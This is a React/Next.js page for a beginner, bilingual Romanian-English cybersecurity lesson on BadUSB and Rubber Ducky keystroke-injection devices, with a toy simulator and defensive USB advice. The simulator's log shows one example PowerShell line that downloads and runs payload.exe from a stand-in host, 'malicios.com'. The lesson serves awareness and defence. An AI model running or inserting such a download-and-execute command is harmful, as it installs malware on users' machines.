"use client";

import React, { useState } from "react";
import Link from "next/link";
import { motion } from "framer-motion";
import { Inter } from "next/font/google";
import Navbar from "@/src/components/Navbar";
import Footer from "@/components/Footer";
import DiscordModal from "@/src/components/DiscordModal";
import { useLocale } from "@/context/LocaleContext";
import {
  ArrowLeft,
  Usb,
  ShieldCheck,
  Clock,
  Sparkles,
  ChevronRight,
  Terminal,
  Cpu,
  HelpCircle,
  ShieldAlert,
  Keyboard,
  Layers,
  Activity,
  AlertTriangle,
  Lock,
} from "lucide-react";

const inter = Inter({
  subsets: ["latin"],
  weight: ["400", "500", "600", "700", "800", "900"],
  variable: "--font-sans",
});



export default function LessonBadUsbPage() {
  const { locale } = useLocale(); const tr = (ro: string, en: string) => locale === "en" ? en : ro;
  const [usbInserted, setUsbInserted] = useState(false);
  const [protectionActive, setProtectionActive] = useState(false);

  return (
    <div className={`${inter.variable} min-h-screen bg-[#fcfcfd] dark:bg-[#09090b] text-zinc-950 dark:text-zinc-100 font-sans selection:bg-[#facc15] selection:text-black relative flex flex-col justify-between`}>

      <Navbar />

      <main className="relative z-10 pt-28 pb-20 px-4 sm:px-6 max-w-4xl mx-auto w-full flex-1 space-y-10">
        
        {/* TOP BAR */}
        <Link 
          href="/cybersecurity" 
          className="inline-flex items-center gap-2 text-xs font-black text-zinc-500 hover:text-zinc-950 dark:text-zinc-400 dark:hover:text-white transition-colors"
        >
          <ArrowLeft className="h-4 w-4" />
          <span>{tr("Înapoi la toate lecțiile", "Back to all lessons")}</span>
        </Link>

        {/* HEADER LECȚIE */}
        <div className="space-y-4 border-b border-zinc-200/80 dark:border-white/[0.08] pb-8">
          <div className="flex items-center gap-2 flex-wrap">
            <span className="text-[10px] font-black uppercase tracking-widest bg-zinc-900 dark:bg-white text-white dark:text-zinc-950 px-3 py-1 rounded-full">
              {tr("Hardware & Gadgeturi", "Hardware & gadgets")}
            </span>
            <div className="flex items-center gap-1.5 text-xs font-bold text-zinc-400">
              <Clock className="h-3.5 w-3.5 text-zinc-500 dark:text-zinc-400" />
              <span>{tr("6 min ghid practic", "6 min read")}</span>
            </div>
            <span className="text-[10px] font-extrabold text-zinc-600 dark:text-zinc-300 bg-zinc-100 dark:bg-white/[0.06] px-2.5 py-0.5 rounded-full border border-zinc-200/80 dark:border-white/[0.08]">
              {tr("Nivel: Ușor", "Beginner")}
            </span>
          </div>

          <h1 className="text-3xl sm:text-5xl font-black text-zinc-950 dark:text-white tracking-tight leading-[1.1]">
            {tr("USB-ul 'Troian': Rubber Ducky & BadUSB", "The Trojan USB: Rubber Ducky & BadUSB")}
          </h1>

          {/* QUOTE BANNER */}
          <div className="pl-4 border-l-4 border-[#facc15] italic font-semibold text-zinc-700 dark:text-zinc-300 text-sm sm:text-base">
            {tr('„Un stick USB care minte calculatorul că este o tastatură hiper-rapidă și scrie comenzi singur.”', '“A USB drive that tricks your computer into thinking it’s a keyboard, then types commands on its own.”')}
          </div>

          {/* BOX CE ÎNVEȚI */}
          <div className="rounded-2xl bg-zinc-950 text-white p-5 space-y-2 shadow-md">
            <div className="flex items-center gap-2 text-[#facc15] text-xs font-black uppercase tracking-widest">
              <Lock className="h-4 w-4" />
              <span>{tr("Ce înveți din asta:", "What you’ll learn:")}</span>
            </div>
            <p className="text-xs sm:text-sm font-medium text-zinc-200">
              {tr("Înțelegi de ce nu trebuie să bagi niciodată în laptop un stick găsit pe stradă.", "Why you should never plug a USB drive you found into your laptop.")}
            </p>
          </div>
        </div>

        {/* MOC 1: SIMULATOR VIZUAL INTERACTIV BADUSB */}
        <div className="space-y-4">
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-2 text-zinc-950 dark:text-white font-black text-lg">
              <Activity className="h-5 w-5 text-zinc-900 dark:text-zinc-100" />
            <h2>{tr("1. Simulator Interactiv: Inserare USB Malicios", "1. Interactive simulation: plugging in a malicious USB")}</h2>
            </div>
            <span className="text-xs font-bold text-zinc-400">{tr("Testare în mediu izolat", "Isolated test environment")}</span>
          </div>

          <div className="rounded-2xl bg-zinc-950 text-white p-5 sm:p-6 space-y-6 shadow-xl border border-zinc-800">
            {/* CONTROALE SIMULATOR */}
            <div className="flex flex-col sm:flex-row items-start sm:items-center justify-between gap-4 border-b border-zinc-800 pb-4">
              <div className="flex items-center gap-2 flex-wrap">
                <button
                  onClick={() => setUsbInserted(!usbInserted)}
                  className={`px-3.5 py-1.5 rounded-full text-xs font-black transition-all ${
                    usbInserted
                      ? "bg-red-600 text-white animate-pulse"
                      : "bg-[#facc15] text-zinc-950 hover:bg-yellow-400"
                  }`}
                >
                  {usbInserted ? tr("Scoate Stick-ul USB", "Remove USB drive") : tr("Introdu Stick-ul Găsit", "Plug in found USB drive")}
                </button>

                <button
                  onClick={() => setProtectionActive(!protectionActive)}
                  className={`px-3.5 py-1.5 rounded-full text-xs font-black transition-all ${
                    protectionActive
                      ? "bg-emerald-500 text-zinc-950"
                      : "bg-zinc-800 text-zinc-400 hover:text-white"
                  }`}
                >
                  {protectionActive ? tr("Blocare Dispozitive HID: ACTIVĂ", "HID device blocking: ON") : tr("Activează Protecție Port USB", "Enable USB port protection")}
                </button>
              </div>
            </div>

            {/* FLUXUL DE COMANDĂ */}
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-4 text-center items-center">
              <div className="bg-zinc-900 border border-zinc-800 p-4 rounded-xl space-y-2">
                <Usb className={`h-6 w-6 mx-auto ${usbInserted ? "text-red-500" : "text-zinc-600 dark:text-zinc-400 "}`} />
                <strong className="text-xs font-black text-white block">Rubber Ducky USB</strong>
                <span className="text-[10px] text-zinc-400 font-mono block">{tr("Cip Microcontroler HID", "HID microcontroller chip")}</span>
              </div>

              <div className="bg-zinc-900 border border-zinc-800 p-4 rounded-xl space-y-2">
                <Keyboard className={`h-6 w-6 mx-auto ${usbInserted ? "text-[#facc15] animate-bounce" : "text-zinc-600 dark:text-zinc-400 "}`} />
                <strong className="text-xs font-black text-white block">{tr("Identificare Sistem", "Device identification")}</strong>
                <span className="text-[10px] text-zinc-400 font-mono block">{tr("Recunoscut ca: Tastatură USB", "Recognized as: USB keyboard")}</span>
              </div>

              <div className={`bg-zinc-900 border p-4 rounded-xl space-y-2 transition-all ${
                usbInserted && !protectionActive ? "border-red-600 bg-red-950/20" : "border-zinc-800"
              }`}>
                <Terminal className={`h-6 w-6 mx-auto ${
                  usbInserted && !protectionActive ? "text-red-500" : "text-emerald-400"
                }`} />
                <strong className="text-xs font-black text-white block">PowerShell console</strong>
                <span className={`text-[10px] font-mono font-bold block ${
                  usbInserted && !protectionActive ? "text-red-400" : "text-emerald-400"
                }`}>
                  {usbInserted && !protectionActive ? tr("EXECUTARE SCRIPT AUTOMAT", "AUTOMATIC SCRIPT RUNNING") : tr("SISTEM ÎN SIGURANȚĂ", "SYSTEM SECURE")}
                </span>
              </div>
            </div>

            {/* JURNAL EXECUȚIE */}
            <div className="bg-zinc-900/90 border border-zinc-800 p-4 rounded-xl font-mono text-xs">
              <div className="text-[10px] font-black text-zinc-500 uppercase tracking-widest mb-1 dark:text-zinc-400">{tr("Terminal Execuție Tastatură", "Keystroke execution log")}</div>
              {!usbInserted && (
                <span className="text-zinc-400">{tr("Niciun dispozitiv conectat la portul USB.", "No device connected to the USB port.")}</span>
              )}
              {usbInserted && !protectionActive && (
                <div className="text-red-400 space-y-1">
                  <p className="font-bold">{tr("INJECTARE VITEZĂ MAXIMĂ: 1000 taste / secundă!", "MAXIMUM TYPING SPEED: 1,000 keystrokes per second!")}</p>
                  <p className="text-zinc-300 text-[11px]">GUI + R -&gt; cmd.exe -&gt; powershell Invoke-WebRequest -Uri malicios.com -OutFile payload.exe -&gt; Start-Process payload.exe</p>
                </div>
              )}
              {usbInserted && protectionActive && (
                <div className="text-emerald-400 space-y-1">
                  <p className="font-bold">{tr("DISPOZITIV NOU BLOCAT: Tastatură neautorizată identificată!", "NEW DEVICE BLOCKED: Unauthorized keyboard detected!")}</p>
                  <p className="text-zinc-300 text-[11px]">{tr("Sistemul a cerut confirmarea utilizatorului înainte de a permite introducerea de comenzi text.", "The system requested user confirmation before allowing text input.")}</p>
                </div>
              )}
            </div>
          </div>
        </div>

        {/* MOC 2: CUM FUNCȚIONEAZĂ ATACUL BADUSB */}
        <div className="space-y-4">
          <div className="flex items-center gap-2 text-zinc-950 dark:text-white font-black text-lg">
            <HelpCircle className="h-5 w-5 text-zinc-900 dark:text-zinc-100" />
            <h2>{tr("2. De ce antivirusul nu blochează un Rubber Ducky?", "2. Why doesn’t antivirus block a Rubber Ducky?")}</h2>
          </div>

          <p className="text-xs sm:text-sm font-semibold text-zinc-600 dark:text-zinc-400 leading-relaxed">
            {tr("Marea problemă a securității hardware este încrederea oarbă pe care calculatoarele o au în dispozitivele de introducere date:", "A major hardware security weakness is that computers blindly trust input devices:")}
          </p>

          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            <div className="rounded-2xl bg-white dark:bg-[#121215] border border-zinc-200 dark:border-white/[0.08] p-4 space-y-2 shadow-2xs">
              <div className="flex items-center gap-2 border-b border-zinc-100 dark:border-white/[0.06] pb-2">
                <Keyboard className="h-4 w-4 text-zinc-900 dark:text-zinc-100" />
                <span className="text-xs font-black text-zinc-950 dark:text-white">HID (Human Interface Device)</span>
              </div>
              <p className="text-xs text-zinc-600 dark:text-zinc-400 font-semibold leading-relaxed">
                {tr("Calculatoarele acceptă instantaneu orice tastatură fără să ceară drivere speciale sau permisiuni de administrator.", "Computers accept keyboards immediately, without asking for special drivers or administrator permission.")}
              </p>
            </div>

            <div className="rounded-2xl bg-white dark:bg-[#121215] border border-zinc-200 dark:border-white/[0.08] p-4 space-y-2 shadow-2xs">
              <div className="flex items-center gap-2 border-b border-zinc-100 dark:border-white/[0.06] pb-2">
                <Terminal className="h-4 w-4 text-zinc-900 dark:text-zinc-100" />
                <span className="text-xs font-black text-zinc-950 dark:text-white">{tr("Viteză Supraumana de Tastare", "Superhuman typing speed")}</span>
              </div>
              <p className="text-xs text-zinc-600 dark:text-zinc-400 font-semibold leading-relaxed">
                {tr("Aparatul tastează comenzi complexe în linia de comandă (PowerShell / Terminal) în doar câteva milisecunde de la introducere.", "The device can type complex commands into PowerShell or a terminal within milliseconds of being plugged in.")}
              </p>
            </div>
          </div>
        </div>

        {/* MOC 3: HARDWARE-UL FOLOSIT */}
        <div className="space-y-4">
          <div className="flex items-center gap-2 text-zinc-950 dark:text-white font-black text-lg">
            <Cpu className="h-5 w-5 text-zinc-900 dark:text-zinc-100" />
            <h2>{tr("3. Tipuri de Dispozitive BadUSB", "3. Types of BadUSB devices")}</h2>
          </div>

          <div className="rounded-2xl bg-white dark:bg-[#121215] border border-zinc-200 dark:border-white/[0.08] p-5 shadow-2xs space-y-4">
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-3 text-xs font-bold">
              <div className="bg-zinc-50 dark:bg-[#18181b] border border-zinc-200/80 dark:border-white/[0.08] p-3 rounded-xl space-y-1">
                <span className="text-[10px] font-black text-zinc-400 block">{tr("DEDICAT", "PURPOSE-BUILT")}</span>
                <span className="block text-zinc-950 dark:text-white">USB Rubber Ducky</span>
                <p className="text-[10px] text-zinc-500 font-medium dark:text-zinc-400">{tr("Dispozitiv creat special pentru teste de penetrare care arată exact ca un stick de memorie obișnuit.", "A penetration-testing device designed to look just like an ordinary USB drive.")}</p>
              </div>

              <div className="bg-zinc-50 dark:bg-[#18181b] border border-zinc-200/80 dark:border-white/[0.08] p-3 rounded-xl space-y-1">
                <span className="text-[10px] font-black text-zinc-400 block">{tr("MICROCONTROLER", "MICROCONTROLLER")}</span>
                <span className="block text-zinc-950 dark:text-white">Digispark ATTiny85 / Raspberry Pi Zero</span>
                <p className="text-[10px] text-zinc-500 font-medium dark:text-zinc-400">{tr("Plăci electronice de dezvoltare extrem de ieftine care pot fi programate să acționeze ca tastaturi automate.", "Low-cost development boards that can be programmed to act as automated keyboards.")}</p>
              </div>

              <div className="bg-zinc-50 dark:bg-[#18181b] border border-zinc-200/80 dark:border-white/[0.08] p-3 rounded-xl space-y-1">
                <span className="text-[10px] font-black text-zinc-400 block">{tr("MULTIFUNCȚIONAL", "MULTI-PURPOSE")}</span>
                <span className="block text-zinc-950 dark:text-white">Flipper Zero / Cabluri O.MG</span>
                <p className="text-[10px] text-zinc-500 font-medium dark:text-zinc-400">{tr("Cabluri de încărcare aparent normale care ascund un cip intern capabil să injecteze comenzi wireless.", "Charging cables that look ordinary but hide a chip capable of injecting commands wirelessly.")}</p>
              </div>
            </div>
          </div>
        </div>

        {/* MOC 4: CUM TE APERI */}
        <div className="space-y-4">
          <div className="flex items-center gap-2 text-zinc-950 dark:text-white font-black text-lg">
            <ShieldCheck className="h-5 w-5 text-zinc-900 dark:text-zinc-100" />
            <h2>{tr("4. Reguli de Aur pentru Securitatea Porturilor USB", "4. Essential USB security practices")}</h2>
          </div>

          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            <div className="rounded-2xl bg-zinc-950 text-white p-4 space-y-2">
              <div className="flex items-center gap-2 border-b border-zinc-800 pb-2">
                <ShieldCheck className="h-4 w-4 text-[#facc15]" />
                <span className="text-xs font-black text-white">{tr("Nu introduceți stick-uri necunoscute", "Never plug in an unknown USB drive")}</span>
              </div>
              <p className="text-xs text-zinc-300 font-semibold leading-relaxed">
                {tr('Rata de succes a atacurilor bazate pe "Social Engineering" (lăsarea de stick-uri în parcări sau birouri) este de peste 60%.', 'Social engineering attacks—such as leaving USB drives in car parks or offices—can be highly effective.')}
              </p>
            </div>

            <div className="rounded-2xl bg-zinc-950 text-white p-4 space-y-2">
              <div className="flex items-center gap-2 border-b border-zinc-800 pb-2">
                <ShieldAlert className="h-4 w-4 text-[#facc15]" />
                <span className="text-xs font-black text-white">{tr("Folosiți adaptoare USB doar pentru încărcare și blocare software", "Use USB data blockers and software controls")}</span>
              </div>
              <p className="text-xs text-zinc-300 font-semibold leading-relaxed">
                {tr("Pentru încărcarea telefonului în locuri publice, folosiți un adaptor care taie pinii de date și permite doar trecerea curentului electric.", "When charging your phone in public, use an adapter that blocks data pins and allows power only.")}
              </p>
            </div>
          </div>

          <div className="bg-amber-50 dark:bg-amber-950/20 border border-amber-200/80 dark:border-amber-500/20 text-amber-950 dark:text-amber-200 p-4 rounded-xl text-xs font-semibold flex items-start gap-3 shadow-2xs">
            <AlertTriangle className="h-5 w-5 text-amber-600 shrink-0 mt-0.5 dark:text-amber-300 " />
            <div>
              <strong>{tr("Avertisment:", "Warning:")}</strong> {tr("Niciun antivirus clasic nu poate opri un dispozitiv BadUSB în secunda conectării, deoarece comanda este privită ca o tastare legitimă a utilizatorului.", "Traditional antivirus may not stop a BadUSB device as soon as it is plugged in, because its commands appear to come from a legitimate keyboard.")}
            </div>
          </div>
        </div>

        {/* BARA DE NAVIGARE LECȚIE URMĂTOARE */}
        <div className="pt-6 border-t border-zinc-200/80 dark:border-white/[0.08] flex items-center justify-between">
          <Link
            href="/cybersecurity/deauth"
            className="inline-flex items-center gap-2 text-xs font-black text-zinc-500 hover:text-zinc-950 dark:text-zinc-400 dark:hover:text-white transition-colors"
          >
            <ArrowLeft className="h-4 w-4" />
            <span>{tr("Lecția 6: Deautentificare Wi-Fi", "Lesson 6: Wi-Fi deauthentication")}</span>
          </Link>

          <Link
            href="/cybersecurity/radio-signal"
            className="inline-flex items-center gap-2 bg-zinc-950 dark:bg-white text-white dark:text-zinc-950 px-5 py-3 rounded-full text-xs font-black hover:bg-zinc-800 dark:hover:bg-zinc-200 transition-all shadow-md hover:scale-105"
          >
            <span>{tr("Următoarea Lecție: Semnale Radio", "Next lesson: radio signals")}</span>
            <ChevronRight className="h-4 w-4 text-[#facc15]" />
          </Link>
        </div>

      </main>

      <Footer />
      <DiscordModal />
    </div>
  );
}
